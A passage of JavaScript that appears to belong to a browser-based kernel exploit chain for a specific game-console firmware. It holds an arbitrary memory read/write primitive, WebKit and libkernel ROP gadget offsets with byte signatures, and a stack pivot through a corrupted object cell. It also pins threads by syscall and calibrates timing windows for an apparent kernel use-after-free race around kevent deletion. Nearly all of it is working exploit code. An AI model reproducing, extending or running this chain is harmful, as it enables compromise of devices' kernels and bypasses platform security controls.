const trialGate = pauseStaticGate();
if (!trialGate.passed) {
stage = "trial-static-gate-" + trial;
throw new Error(stage);
}
initArenas();
const trialSnapshot = snapshotArenas();
go.u8.fill(0); ready.u8.fill(0);
workerDoneWord.u8.fill(0); mainT1.u8.fill(0);
mainT2.u8.fill(0); workerT0.u8.fill(0);
workerT1.u8.fill(0);
if (affinityOnly || nativeRealtime) {
workerCheckMask.u8.fill(0);
workerCheckPrio.u8.fill(0);
workerRestoreDone.u8.fill(0);
[workerRestoreRc, workerRestoreCheckRc,
workerRestorePrioRc,
workerRestorePrioCheckRc].forEach(sentinel);
}
mainClockRc.concat(workerClockRc, mainPauseRc,
[workerPauseRc, nativeAffRc, nativePrioRc,
mainSetAffRc, mainSetPrioRc,
mainNativeCheckRc,
mainNativePrioCheckRc])
.forEach(sentinel);
if (nativeRealtime)
[workerPinRc, workerPinPrioRc]
.forEach(sentinel);
const sa = nativeRealtime
? { returned: true, rc: 0, skipped: true }
: setAffinity(mainOneMask);
const sp = (affinityOnly || nativeRealtime)
? { returned: true, rc: 0, skipped: true }
: setPriority(mainWorkPrio);
const setBack = verifyMain(nativeRealtime
? mainSavedMask : mainOneMask,
(affinityOnly || nativeRealtime)
? mainSavedPrio : mainWorkPrio);
if (sa.rc !== 0 || sp.rc !== 0
|| !setBack.affinityMatches
|| !setBack.priorityMatches) {
stage = "set-main-scheduling-" + trial;
throw new Error(stage);
}
if (nativeRealtime) workerPinDispatched = true;
currentSync = rpc("fireWhenU32",
go.addr.low, go.addr.hi, 1,
ready.addr.low, ready.addr.hi,
phaseWorkerCtx.S.low, phaseWorkerCtx.S.hi,
WORKER_WAIT_TIMEOUT_MS);
workerTaskKnownDone = false;
const readyDeadline = Date.now()
+ WORKER_READY_TIMEOUT_MS;
while (Date.now() < readyDeadline
&& (p.read4(ready.addr) >>> 0) !== 1) {}
if ((p.read4(ready.addr) >>> 0) !== 1) {
stage = "worker-not-ready-" + trial;
throw new Error(stage);
}
triggerPrepared(phaseMainCtx);
const nativeMainRestored = !nativeRealtime
|| (readI32(mainSetAffRc) === 0
&& readI32(mainSetPrioRc) === 0
&& readI32(mainNativeCheckRc) === 0
&& readI32(mainNativePrioCheckRc) === 0
&& bytesEqual(mainCheckMask,
mainSavedMask, 16)
&& bytesEqual(mainCheckPrio,
mainSavedPrio, 4));
mainRestoredReadback = verifyMain(mainSavedMask,
mainSavedPrio);
mainSchedulingRestored = readI32(nativeAffRc) === 0
&& (affinityOnly
|| readI32(nativePrioRc) === 0)
&& nativeMainRestored
&& mainRestoredReadback.affinityMatches
&& mainRestoredReadback.priorityMatches;
if (!mainSchedulingRestored) {
stage = "native-main-restore-" + trial;
throw new Error(stage);
}
let wr = await waitTask(currentSync, 1000);
if (!wr.done) wr = await waitTask(currentSync, 2200);
workerTaskKnownDone = wr.done;
if (wr.done) currentSync = null;
const workerDone = wr.done && !!wr.value
&& wr.value.fired === true
&& wr.value.timedOut === false
&& (p.read4(workerDoneWord.addr) >>> 0) === 1;
if (!workerDone
|| mainClockRc.some(function (a) {
return readI32(a) !== 0;
})
|| workerClockRc.some(function (a) {
return readI32(a) !== 0;
})
|| !mainPauseRc.every(direct22)
|| !direct22(workerPauseRc)) {
stage = "phase-chain-result-" + trial;
throw new Error(stage);
}
const diff = firstArenaDiff(trialSnapshot);
if (diff) {
stage = "pause-arena-mutated-" + trial;
operationError = JSON.stringify(diff);
throw new Error(stage);
}
if (nativeRealtime
&& (readI32(workerPinRc) !== 0
|| readI32(workerPinPrioRc) !== 0)) {
stage = "native-worker-set-" + trial;
throw new Error(stage);
}
if (affinityOnly || nativeRealtime) {
workerSchedulingRestored
= (p.read4(workerRestoreDone.addr) >>> 0) === 1
&& readI32(workerRestoreRc) === 0
&& (affinityOnly
|| readI32(workerRestorePrioRc) === 0)
&& readI32(workerRestoreCheckRc) === 0
&& readI32(workerRestorePrioCheckRc) === 0
&& bytesEqual(workerCheckMask,
workerSavedMask, 16)
&& bytesEqual(workerCheckPrio,
workerSavedPrio, 4);
if (!workerSchedulingRestored) {
stage = "native-worker-restore-" + trial;
throw new Error(stage);
}
}
const a = readNs(mainT1), z = readNs(mainT2);
const w0 = readNs(workerT0), w1 = readNs(workerT1);
if (![a, z, w0, w1].every(Number.isFinite)
|| z < a || w1 < w0) {
stage = "timestamps-" + trial;
throw new Error(stage);
}
samples.push({ trial: trial, paceNs: z - a,
workerPauseNs: w1 - w0,
workerFromMainT2Ns: w1 - z,
mainPauseRc: mainPauseRc.map(readU32Hi),
workerPauseRc: readU32Hi(workerPauseRc),
arenasUnchanged: true });
}
} catch (e) {
if (!operationError)
operationError = (e && e.message)
? e.message : String(e);
if (!stage) stage = "exception";
} finally {
if (currentSync) {
const tail = await waitTask(currentSync, 2200);
workerTaskKnownDone = tail.done;
if (tail.done) currentSync = null;
}
if (mainSavedValid) {
mainRestoreAffinity = setAffinity(mainSavedMask);
mainRestorePriority = affinityOnly
? { returned: true, rc: 0, skipped: true }
: setPriority(mainSavedPrio);
mainRestoredReadback = verifyMain(mainSavedMask,
mainSavedPrio);
if (mainRestoreAffinity.rc !== 0
|| mainRestorePriority.rc !== 0
|| !mainRestoredReadback.affinityMatches
|| !mainRestoredReadback.priorityMatches) {
mainRestoreAffinity = setAffinity(mainSavedMask);
mainRestorePriority = affinityOnly
? { returned: true, rc: 0, skipped: true }
: setPriority(mainSavedPrio);
mainRestoredReadback = verifyMain(mainSavedMask,
mainSavedPrio);
}
mainSchedulingRestored = mainRestoreAffinity.rc === 0
&& mainRestorePriority.rc === 0
&& mainRestoredReadback.affinityMatches
&& mainRestoredReadback.priorityMatches;
}
if (!workerPinDispatched) {
workerSchedulingRestored = true;
} else if (!workerSchedulingRestored
&& workerSavedValid && workerRestoreCtx
&& workerTaskKnownDone) {
workerCheckMask.u8.fill(0);
workerCheckPrio.u8.fill(0);
workerRestoreDone.u8.fill(0);
workerTaskKnownDone = false;
const restoreTask = rpc("fire",
workerRestoreCtx.S.low,
workerRestoreCtx.S.hi);
workerRestoreResult = await waitTask(restoreTask, 3500);
workerTaskKnownDone = workerRestoreResult.done;
workerSchedulingRestored = workerRestoreResult.done
&& (p.read4(workerRestoreDone.addr) >>> 0) === 1
&& readI32(workerRestoreRc) === 0
&& (affinityOnly
|| readI32(workerRestorePrioRc) === 0)
&& readI32(workerRestoreCheckRc) === 0
&& readI32(workerRestorePrioCheckRc) === 0
&& bytesEqual(workerCheckMask,
workerSavedMask, 16)
&& bytesEqual(workerCheckPrio,
workerSavedPrio, 4);
}
if (!affinityOnly
&& ((mainSavedValid && !mainSchedulingRestored)
|| (workerPinDispatched
&& (!workerSchedulingRestored
|| !workerTaskKnownDone))))
hrtDeferredState = true;
hrtPinnedPhaseActive = false;
hrtA4TransactionActive = false;
}
const paces = samples.map(function (v) {
return v.paceNs;
});
const deltas = samples.map(function (v) {
return v.workerFromMainT2Ns;
});
const workerPaces = samples.map(function (v) {
return v.workerPauseNs;
});
const sortedPaces = paces.slice().sort(function (a, b) {
return a - b;
});
const sortedDeltas = deltas.slice().sort(function (a, b) {
return a - b;
});
const sortedWorker = workerPaces.slice().sort(function (a, b) {
return a - b;
});
const complete = samples.length === trials;
const lastSample = complete ? sortedPaces.length - 1 : -1;
const middleSample = complete
? Math.floor(sortedPaces.length / 2) : -1;
const paceGate = complete && trials === 9
&& sortedPaces[0] >= 405000
&& sortedPaces[8] <= 415000
&& sortedPaces[8] - sortedPaces[0] <= 4000;
const deltaGate = complete && trials === 9
&& sortedDeltas[0] >= 3000
&& sortedDeltas[8] <= 12000
&& sortedDeltas[8] - sortedDeltas[0] <= 4000;
const workerSpreadGate = complete && trials === 9
&& sortedWorker[8] - sortedWorker[0] <= 4000;
const postGate = pauseStaticGate();
const measurementPassed = complete && preflightPassed
&& postGate.passed && workerPinned
&& mainSchedulingRestored && workerSchedulingRestored
&& !operationError;
const timingGatePassed = measurementPassed && paceGate
&& deltaGate && workerSpreadGate;
const medianPace = complete
? sortedPaces[middleSample] : null;
const medianDelta = complete
? sortedDeltas[middleSample] : null;
const nsPerPauseEstimate = complete && totalCount > 0
? medianPace / totalCount : null;
let recommendedWorkerCount = null;
if (Number.isFinite(medianDelta)
&& Number.isFinite(nsPerPauseEstimate)
&& nsPerPauseEstimate > 0)
recommendedWorkerCount = Math.max(0,
Math.min(MAX_COUNT, workerCount + Math.round(
(TARGET_DELTA_NS - medianDelta)
/ nsPerPauseEstimate)));
return {
proof: PROOF, firmware: key,
pausePhaseVersion: PAUSE_PHASE_VERSION,
destructiveWorkAttempted: false, noHrtObject: true,
noSignal: true, syscallFreeBurn: true,
noOutlierDeletion: true, passed: measurementPassed,
timingGatePassed: timingGatePassed,
readyForRisk: false,
stage: stage || (measurementPassed && !timingGatePassed
&& !affinityOnly && !nativeRealtime
? "timing-out-of-gate" : null),
operationError: operationError,
totalCount: totalCount, preCount: preCount,
postCount: postCount, workerCount: workerCount,
trials: trials, affinityOnly: affinityOnly,
nativeRealtime: nativeRealtime,
priorityMutated: !affinityOnly,
mainCore: MAIN_CORE,
workerCore: WORKER_CORE,
targetDeltaNs: TARGET_DELTA_NS,
samples: samples,
paceGate: paceGate, deltaGate: deltaGate,
workerSpreadGate: workerSpreadGate,
minPaceNs: complete ? sortedPaces[0] : null,
maxPaceNs: complete ? sortedPaces[lastSample] : null,
minDeltaNs: complete ? sortedDeltas[0] : null,
maxDeltaNs: complete ? sortedDeltas[lastSample] : null,
medianPaceNs: medianPace,
medianDeltaNs: medianDelta,
nsPerPauseEstimate: nsPerPauseEstimate,
recommendedWorkerCount: recommendedWorkerCount,
recommendationIsReportOnly: true,
preflight: { passed: preflightPassed,
directReturns: preflightRc.map(readU32Hi),
buffersUnchanged: !preflightDiff,
firstDiff: preflightDiff, gate: staticGate },
postflightGate: postGate,
workerAffinity: {
savedMask: bytesHex(workerSavedMask, 16),
targetMask: bytesHex(workerOneMask, 16),
restoredMask: bytesHex(workerCheckMask, 16),
savedRtprio: bytesHex(workerSavedPrio, 4),
targetRtprio: bytesHex(affinityOnly
? workerSavedPrio : workerWorkPrio, 4),
restoredRtprio: bytesHex(workerCheckPrio, 4),
read: workerReadResult, pin: workerPinResult,
restore: workerRestoreResult,
pinned: workerPinned,
restored: workerSchedulingRestored,
taskKnownDone: workerTaskKnownDone
},
mainSchedulingRestored: mainSchedulingRestored,
mainRestoredReadback: mainRestoredReadback,
pageReloadRequired: hrtWorkerPauseUnknown
|| (affinityOnly
&& ((mainSavedValid && !mainSchedulingRestored)
|| (workerPinDispatched
&& (!workerSchedulingRestored
|| !workerTaskKnownDone)))),
powerCycleRequired: !affinityOnly && ((mainSavedValid
&& !mainSchedulingRestored)
|| (workerPinDispatched
&& (!workerSchedulingRestored
|| !workerTaskKnownDone)))
};
};
const hrtAffinityPausePhaseProof = function (totalCount,
postCount,
workerCount) {
return hrtPinnedPausePhaseProof(totalCount, postCount,
workerCount, 1, true);
};
const hrtNativeRealtimePausePhaseProof = function (totalCount,
postCount,
workerCount,
trials) {
totalCount = totalCount === undefined ? 12968 : totalCount;
postCount = postCount === undefined ? 540 : postCount;
workerCount = workerCount === undefined ? 61 : workerCount;
trials = trials === undefined ? 1 : trials;
return hrtPinnedPausePhaseProof(totalCount, postCount,
workerCount, trials, false, true);
};
let hrtUafWriteAttempted = false;
const HRT_A4_LIVE_ENABLED = true;
const HRT_A4_TSC_HARD_CAP = 8192;
const HRT_A4_DELETE_MIN_NS = 400000;
const HRT_A4_DELETE_MAX_NS = 430000;
const HRT_A4_MAX_ADD_BRACKET_NS = HRT_A4_DELETE_MAX_NS
- HRT_A4_DELETE_MIN_NS;
const HRT_A4_DISPATCH_GUARD_PLAN_VERSION
= "a4-final-upper-kevent-v2";
const HRT_A4_DISPATCH_GUARD_TTL_MS = 10000;
const HRT_A4_DISPATCH_GUARD_MIN_TRIALS = 64;
const HRT_A4_ABORT = {
NONE: 0,
ADD_RC: 0x41444421,
EMPTY_WINDOW: 0x454d5054,
EVF_SET_RC: 0x45564621,
RENDEZVOUS: 0x434d5021,
FINAL_RENDEZVOUS: 0x46434d50,
DEADLINE_CAP: 0x43415021,
DEADLINE_LATE: 0x4c415445
};
const hrtA4FailClosedStructuralProof = function () {
const PROOF = "HRT-A4-EMPIRICAL-STRUCTURAL-SAFE";
const wk = function (rva) { return g(rva); };
const lk = function (rva) {
return libkernelBase.add32(rva);
};
const stubBytes = function (num) {
num = num >>> 0;
return [0x48,0xc7,0xc0,
num & 0xff, (num >>> 8) & 0xff,
(num >>> 16) & 0xff, (num >>> 24) & 0xff,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3];
};
const specs = [
{ name: "POP_RAX_RET", addr: wk(off.wk_POP_RAX_RET),
bind: "POP_RAX_RET", bytes: [0x58,0xc3] },
{ name: "POP_RCX_RET", addr: wk(off.wk_POP_RCX_RET),
bind: "POP_RCX_RET", bytes: [0x59,0xc3] },
{ name: "POP_RDX_RET", addr: wk(off.wk_POP_RDX_RET),
bind: "POP_RDX_RET", bytes: [0x5a,0xc3] },
{ name: "POP_RDI_RET", addr: wk(off.wk_POP_RDI_RET),
bind: "POP_RDI_RET", bytes: [0x5f,0xc3] },
{ name: "POP_RSI_RET", addr: wk(off.wk_POP_RSI_RET),
bind: "POP_RSI_RET", bytes: [0x5e,0xc3] },
{ name: "POP_RSP_RET", addr: wk(0x6f017),
bytes: [0x5c,0xc3] },
{ name: "MOV_PTR_RDI_RAX_RET",
addr: wk(off.wk_MOV_QWORD_PTR_RDI_RAX_RET),
bind: "MOV_RDI_RAX_RET",
bytes: [0x48,0x89,0x07,0xc3] },
{ name: "LEAVE_RET", addr: wk(off.wk_LEAVE_RET),
bind: "LEAVE_RET", bytes: [0xc9,0xc3] },
{ name: "ADD_RAX_RCX_RET", addr: wk(0x80f67),
bytes: [0x48,0x01,0xc8,0xc3] },
{ name: "CMOVE_RAX_RCX_RET", addr: wk(0x91fae),
bytes: [0x48,0x0f,0x44,0xc1,0xc3] },
{ name: "PUSH_RAX_RET", addr: wk(0x58dd3),
bytes: [0x50,0xc3] },
{ name: "SUB_RAX_PTR_RDI_10_RET", addr: wk(0x1242534),
bytes: [0x48,0x2b,0x47,0x10,0xc3] },
{ name: "CMOVB_RAX_RCX_RET", addr: wk(0x4cfa37),
bytes: [0x48,0x0f,0x42,0xc1,0xc3] },
{ name: "DEC_DWORD_PTR_RAX_RET", addr: wk(0x2a6093),
bytes: [0xff,0x08,0xc3] },
{ name: "PAUSE_SAFE_RET", addr: wk(0x144880b),
bytes: [0xf3,0x90,0x90,0x90,0x90,0xb0,0x01,0xc3] },
{ name: "CPUID_WEBKIT_SERIALIZER", addr: wk(0x4af150),
bytes: [0x53,0x89,0xf1,0x89,0xf8,0x0f,0xa2,0x89,
0xc9,0x48,0xc1,0xe2,0x20,0x48,0xc1,0xe3,
0x20,0x89,0xc0,0x48,0x09,0xca,0x48,0x09,
0xd8,0x5b,0xc3] },
{ name: "RDTSC13", addr: lk(0x5190),
bytes: [0x0f,0x31,0x89,0xc0,0x48,0xc1,0xe2,0x20,
0x48,0x09,0xd0,0xc3] },
{ name: "TSC_FREQUENCY", addr: lk(0x0bb0),
bytes: [0x55,0x48,0x89,0xe5,0x53,0x48,0x83,0xec,
0x18,0x48,0x8d,0x1d,0x50,0x08,0x06,0x00] },
{ name: "PROCESS_COUNTER_FREQUENCY", addr: lk(0x162a0),
bytes: [0x55,0x48,0x89,0xe5,0x53,0x48,0x83,0xec,
0x18,0x48,0x8d,0x1d,0x60,0xb1,0x04,0x00] },
{ name: "PROCESS_COUNTER", addr: lk(0x14e30),
bytes: [0x48,0x8b,0x0d,0x91,0xc7,0x04,0x00,0x0f,
0x31,0x48,0x3b,0x0d,0x88,0xc7,0x04,0x00,
0x75,0xee,0x48,0xc1,0xe2,0x20,0x89,0xc0,
0x48,0x09,0xd0,0x48,0x29,0xc8,0xc3] },
{ name: "KEVENT_STUB", addr: stubAddr.get(SYS.kevent),
bytes: stubBytes(SYS.kevent) },
{ name: "EVF_SET_STUB", addr: stubAddr.get(SYS.evf_set),
bytes: stubBytes(SYS.evf_set) }
];
const gates = [];
let allMatched = key === "13.00";
for (let i = 0; i < specs.length; i++) {
const s = specs[i], got = [];
let error = null;
try {
for (let j = 0; j < s.bytes.length; j++)
got.push(p.read1(s.addr.add32(j)) & 0xff);
} catch (e) {
error = (e && e.message) ? e.message : String(e);
}
let bytesMatched = !error
&& got.length === s.bytes.length;
for (let j = 0; bytesMatched && j < s.bytes.length; j++) {
const exact = got[j] === s.bytes[j];
const rexOk = !!s.rexTolerant && j === 0
&& (got[j] & 0xf0) === 0x40
&& (got[j] & 0x09) === (s.bytes[j] & 0x09);
bytesMatched = exact || rexOk;
}
const bindingMatched = !s.bind
|| (!!G[s.bind] && sameI64(G[s.bind], s.addr));
const matched = bytesMatched && bindingMatched;
allMatched = allMatched && matched;
gates.push({ name: s.name, matched: matched,
bindingMatched: bindingMatched,
expected: hexBytes(s.bytes), got: hexBytes(got),
error: error });
}
const memcmpMatched = !!hrtVerifiedMemcmpTarget();
allMatched = allMatched && memcmpMatched;
return {
proof: PROOF, firmware: key, passed: allMatched,
liveEnabled: HRT_A4_LIVE_ENABLED,
destructiveWorkAttempted: false,
kernelWorkAttempted: false,
schedulingMutated: false, signalUsed: false,
hrtObjectCreated: false,
strictlyFailClosed: false,
limitation:
"one-shot empirical path: a deschedule between final selection and EV_DELETE can consume the rescue signal early",
memcmpSignatureMatched: memcmpMatched,
schedulePlanVersion: HRT_SCHEDULE_PLAN_VERSION,
tscWindowNs: [HRT_A4_DELETE_MIN_NS,
HRT_A4_DELETE_MAX_NS],
tscWindowAnchors: {
lower: "post-add", upper: "pre-add",
maxAddBracketNs: HRT_A4_MAX_ADD_BRACKET_NS,
upperRequiresFreshDispatchGuard: true,
dispatchGuardPlan:
HRT_A4_DISPATCH_GUARD_PLAN_VERSION
},
hardCap: HRT_A4_TSC_HARD_CAP,
branchPolicy: "default-abort; zero-only-continuation",
contexts: ["entry/add", "post-add/bounds",
"pacing/evf-set", "rendezvous/memcmp",
"deadline-lower", "deadline-upper",
"final-rendezvous/memcmp", "final-deadline-upper",
"final-late-abort", "delete",
"pre-hrt-abort", "post-hrt-abort",
"worker/wait-rc", "worker/delete-selected",
"worker/delete-not-returned", "worker/kill-first",
"worker/no-signal"],
onlyDeleteEdge:
"two-memcmp-zero && lower-reached && two-upper-checks-below-guarded-bound",
workerSignalEdge:
"evf_wait==0 && deleteSelected==1 && deleteReturned==0; thr_kill precedes clock_gettime",
gates: gates
};
};
const hrtA4DispatchGuardProof = function (trials, core) {
const PROOF = "HRT-A4-DISPATCH-GUARD-SAFE";
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
trials = trials === undefined
? HRT_A4_DISPATCH_GUARD_MIN_TRIALS : (trials | 0);
core = core === undefined ? 6 : (core | 0);
hrtVerifiedA4DispatchGuard = null;
if (trials < HRT_A4_DISPATCH_GUARD_MIN_TRIALS
|| trials > 256 || core < 0 || core >= 128)
return { proof: PROOF, passed: false,
stage: "arguments", trials: trials, core: core };
if (hrtA4DispatchGuardActive || hrtPinnedPhaseActive
|| hrtA4TransactionActive || hrtPinnedPhaseUnknown)
return { proof: PROOF, passed: false,
stage: hrtPinnedPhaseUnknown
? "prior-worker-task-unknown" : "already-running",
pageReloadRequired: hrtPinnedPhaseUnknown };
if (hrtDeferredState || hrtDeferredKqs.length)
return { proof: PROOF, passed: false,
stage: "deferred-state-present",
powerCycleRequired: true };
if (!G.POP_R9_RET || !stubAddr.has(SYS.kevent)
|| !stubAddr.has(SYS.kqueue)
|| !stubAddr.has(SYS.close)
|| !stubAddr.has(SYS.cpuset_getaffinity)
|| !stubAddr.has(SYS.cpuset_setaffinity)
|| !stubAddr.has(SYS.rtprio_thread))
return { proof: PROOF, passed: false,
stage: "gadget-or-kevent-stub" };
const structural = hrtA4FailClosedStructuralProof();
if (!structural.passed)
return { proof: PROOF, passed: false,
stage: "structural-gate", structural: structural };
const savedMask = alloc(0x10), oneMask = alloc(0x10);
const checkMask = alloc(0x10), restoredMask = alloc(0x10);
const savedPrio = alloc(8), workPrio = alloc(8);
const checkPrio = alloc(8), restoredPrio = alloc(8);
const record = alloc(0x30), marker = alloc(8);
const keventRc = alloc(8);
const guardCtx = makeCtx("hrt-a4-dispatch-guard", 0x4000);
const dispatchCtx = makeCtx("hrt-a4-dispatch-null-kevent",
0x4000);
const abortCtx = makeCtx("hrt-a4-dispatch-branch-abort",
0x4000);
if (!guardCtx || !dispatchCtx || !abortCtx)
return { proof: PROOF, passed: false,
stage: "context-allocation" };
[savedMask, oneMask, checkMask, restoredMask, savedPrio,
workPrio, checkPrio, restoredPrio, record, marker,
keventRc].forEach(function (a) { a.u8.fill(0); });
oneMask.u8[(core / 8) | 0] = 1 << (core & 7);
workPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
workPrio.dv.setUint16(2, RTP, true);
const invokeSc = function () {
const args = Array.prototype.slice.call(arguments);
try {
const v = sc.apply(null, args);
return { returned: true, rc: v.i32 };
} catch (e) {
return { returned: false, rc: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const getAffinity = function (dst) {
dst.u8.fill(0);
return invokeSc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr);
};
const setAffinity = function (src) {
return invokeSc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr);
};
const getPriority = function (dst) {
dst.u8.fill(0);
return invokeSc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr);
};
const setPriority = function (src) {
return invokeSc(SYS.rtprio_thread, RTP_SET,
0, src.addr);
};
const qwordAt = function (b, at) {
return { lo: b.dv.getUint32(at, true) >>> 0,
hi: b.dv.getUint32(at + 4, true) >>> 0 };
};
const u64Delta = function (a, b) {
const alo = a.lo >>> 0, blo = b.lo >>> 0;
const lo = (alo - blo) >>> 0;
const borrow = alo < blo ? 1 : 0;
const hi = ((a.hi >>> 0) - (b.hi >>> 0)
- borrow) >>> 0;
if (hi > 0x1fffff) return null;
const n = hi * 0x100000000 + lo;
return Number.isSafeInteger(n) ? n : null;
};
const bytesEqual = function (a, b, n) {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const T = {
popRax: g(off.wk_POP_RAX_RET),
popRcx: g(off.wk_POP_RCX_RET),
popRdx: g(off.wk_POP_RDX_RET),
popRdi: g(off.wk_POP_RDI_RET),
popRsi: g(off.wk_POP_RSI_RET),
popRsp: g(0x6f017),
store: g(off.wk_MOV_QWORD_PTR_RDI_RAX_RET),
add: g(0x80f67), cmovb: g(0x4cfa37),
pushRax: g(0x58dd3), sub: g(0x1242534),
cpuid: g(0x4af150),
rdtsc: libkernelBase.add32(0x5190)
};
const appendSerializedTsc = function (insts) {
insts.push(T.popRdi, 0, T.popRsi, 0,
T.cpuid, T.rdtsc);
};
const belowBranch = function (continueStart, abortStart) {
return [
T.popRax, T.popRsp,
T.popRcx, T.popRdx,
T.cmovb, T.pushRax,
abortStart,
T.popRsp, continueStart
];
};
const ctxStart = function (c) {
return p.read8(c.P.add32(off.pivot_view_sp));
};
const triggerGuard = function (insts) {
layout(guardCtx, insts, -1);
cellCorrupted = true;
p.write8(mainPivotAddr, guardCtx.S);
try { Math.expm1(mainPivotObj); }
finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
let stage = "preflight", kq = -1, frequency = null;
let processFrequency = null, processCounterMonotonic = false;
let savedAffinity = null, savedPriority = null;
let setAffinityResult = null, setPriorityResult = null;
let workAffinity = null, workPriority = null;
let restoreAffinity = null, restorePriority = null;
let restoredAffinity = null, restoredPriority = null;
let schedulingTouched = false, schedulingRestored = false;
let closeResult = null, cleanupVerified = false;
let samples = [], maxCycles = null, maxNs = null;
let guardCycles = null, guardNs = null, cycleBudget = null;
let allTrialsPassed = false, operationError = null;
hrtA4DispatchGuardActive = true;
try {
const fq = callAddr(libkernelBase.add32(0x0bb0));
const pfq = callAddr(libkernelBase.add32(0x162a0));
const pc0 = callAddr(libkernelBase.add32(0x14e30));
const pc1 = callAddr(libkernelBase.add32(0x14e30));
frequency = (fq.hi >>> 0) * 0x100000000
+ (fq.lo >>> 0);
processFrequency = (pfq.hi >>> 0) * 0x100000000
+ (pfq.lo >>> 0);
processCounterMonotonic = (pc1.hi >>> 0) > (pc0.hi >>> 0)
|| ((pc1.hi >>> 0) === (pc0.hi >>> 0)
&& (pc1.lo >>> 0) > (pc0.lo >>> 0));
if (!Number.isSafeInteger(frequency)
|| frequency < 100000000
|| frequency > 5000000000
|| processFrequency !== frequency
|| !processCounterMonotonic)
throw new Error("dispatch-frequency");
savedAffinity = getAffinity(savedMask);
savedPriority = getPriority(savedPrio);
if (!savedAffinity.returned || savedAffinity.rc !== 0
|| !savedPriority.returned
|| savedPriority.rc !== 0)
throw new Error("save-scheduling");
if (!(savedMask.u8[(core / 8) | 0]
& (1 << (core & 7))))
throw new Error("core-not-in-saved-mask");
kq = sc(SYS.kqueue).i32;
if (kq < 0) throw new Error("kqueue");
const abortDone = chain(abortCtx)
.store(marker.addr, 0x42414421).end();
layout(abortCtx, abortDone.insts, abortDone.targetIdx);
const abortStart = ctxStart(abortCtx);
let dispatchBuild = chain(dispatchCtx)
.store(marker.addr, 1)
.args([kq, 0, 0, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(keventRc.addr);
const endTsc = [];
appendSerializedTsc(endTsc);
endTsc.push(T.popRdi, record.addr.add32(0x10), T.store);
dispatchBuild = dispatchBuild.rawList(endTsc);
const dispatchDone = dispatchBuild.end();
layout(dispatchCtx, dispatchDone.insts,
dispatchDone.targetIdx);
const dispatchStart = ctxStart(dispatchCtx);
const guardInsts = [];
appendSerializedTsc(guardInsts);
guardInsts.push(
T.popRdi, record.addr.add32(0x00), T.store,
T.popRdi, record.addr.add32(0x08), T.sub
);
Array.prototype.push.apply(guardInsts,
belowBranch(dispatchStart, abortStart));
schedulingTouched = true;
setAffinityResult = setAffinity(oneMask);
if (!setAffinityResult.returned
|| setAffinityResult.rc !== 0)
throw new Error("set-affinity");
setPriorityResult = setPriority(workPrio);
if (!setPriorityResult.returned
|| setPriorityResult.rc !== 0)
throw new Error("set-priority");
workAffinity = getAffinity(checkMask);
workPriority = getPriority(checkPrio);
if (!workAffinity.returned || workAffinity.rc !== 0
|| !workPriority.returned || workPriority.rc !== 0
|| !bytesEqual(checkMask, oneMask, 16)
|| !bytesEqual(checkPrio, workPrio, 4))
throw new Error("work-scheduling-readback");
stage = "measure";
for (let i = 0; i < trials; i++) {
record.u8.fill(0); marker.u8.fill(0);
keventRc.dv.setUint32(0, 0x7f7f7f7f, true);
record.dv.setUint32(0x18, 0xffffffff, true);
record.dv.setUint32(0x1c, 0xffffffff, true);
layout(dispatchCtx, dispatchDone.insts,
dispatchDone.targetIdx);
triggerGuard(guardInsts);
const delta = u64Delta(qwordAt(record, 0x10),
qwordAt(record, 0x00));
const rc = keventRc.dv.getInt32(0, true);
const markerValue = marker.dv.getUint32(0, true) >>> 0;
if (delta === null || delta <= 0 || rc !== 0
|| markerValue !== 1)
throw new Error("trial-" + i);
samples.push(delta);
}
samples.sort(function (a, b) { return a - b; });
maxCycles = samples[samples.length - 1];
maxNs = Math.ceil(maxCycles * 1000000000 / frequency);
const padCycles = Math.max(Math.ceil(maxCycles / 4),
Math.ceil(frequency / 1000000));
guardCycles = maxCycles + padCycles;
guardNs = Math.ceil(guardCycles * 1000000000 / frequency);
cycleBudget = Math.floor(frequency
* HRT_A4_DELETE_MAX_NS / 1000000000)
- Math.ceil(frequency
* HRT_A4_DELETE_MIN_NS / 1000000000);
allTrialsPassed = samples.length === trials
&& Number.isSafeInteger(cycleBudget)
&& guardCycles < cycleBudget;
if (!allTrialsPassed)
throw new Error("dispatch-ceiling-exhausts-window");
stage = "measured";
} catch (e) {
operationError = (e && e.message) ? e.message : String(e);
if (stage === "preflight" || stage === "measure")
stage = operationError;
} finally {
if (schedulingTouched) {
restoreAffinity = setAffinity(savedMask);
restorePriority = setPriority(savedPrio);
restoredAffinity = getAffinity(restoredMask);
restoredPriority = getPriority(restoredPrio);
schedulingRestored = !!restoreAffinity
&& restoreAffinity.returned
&& restoreAffinity.rc === 0
&& !!restorePriority && restorePriority.returned
&& restorePriority.rc === 0
&& !!restoredAffinity && restoredAffinity.returned
&& restoredAffinity.rc === 0
&& !!restoredPriority && restoredPriority.returned
&& restoredPriority.rc === 0
&& bytesEqual(restoredMask, savedMask, 16)
&& bytesEqual(restoredPrio, savedPrio, 4);
}
if (kq >= 0) closeResult = invokeSc(SYS.close, kq);
cleanupVerified = kq < 0 || (!!closeResult
&& closeResult.returned && closeResult.rc === 0);
hrtA4DispatchGuardActive = false;
}
if (schedulingTouched && !schedulingRestored) {
hrtPinnedPhaseUnknown = true;
if (!operationError) stage = "scheduling-restore-unverified";
} else if (!cleanupVerified && !operationError) {
stage = "kqueue-close-unverified";
}
const passed = allTrialsPassed && schedulingRestored
&& cleanupVerified && !operationError;
if (passed) {
hrtVerifiedA4DispatchGuard = {
firmware: key,
planVersion: HRT_A4_DISPATCH_GUARD_PLAN_VERSION,
mode: "null-kevent-return-conservative-superset",
core: core, trials: trials, tscFrequency: frequency,
processCounterFrequency: processFrequency,
processCounterMonotonic: processCounterMonotonic,
mainRtp: RTP, priorityType: RTP_PRIO_FIFO,
maxCycles: maxCycles, maxNs: maxNs,
guardCycles: guardCycles, guardNs: guardNs,
cycleBudget: cycleBudget,
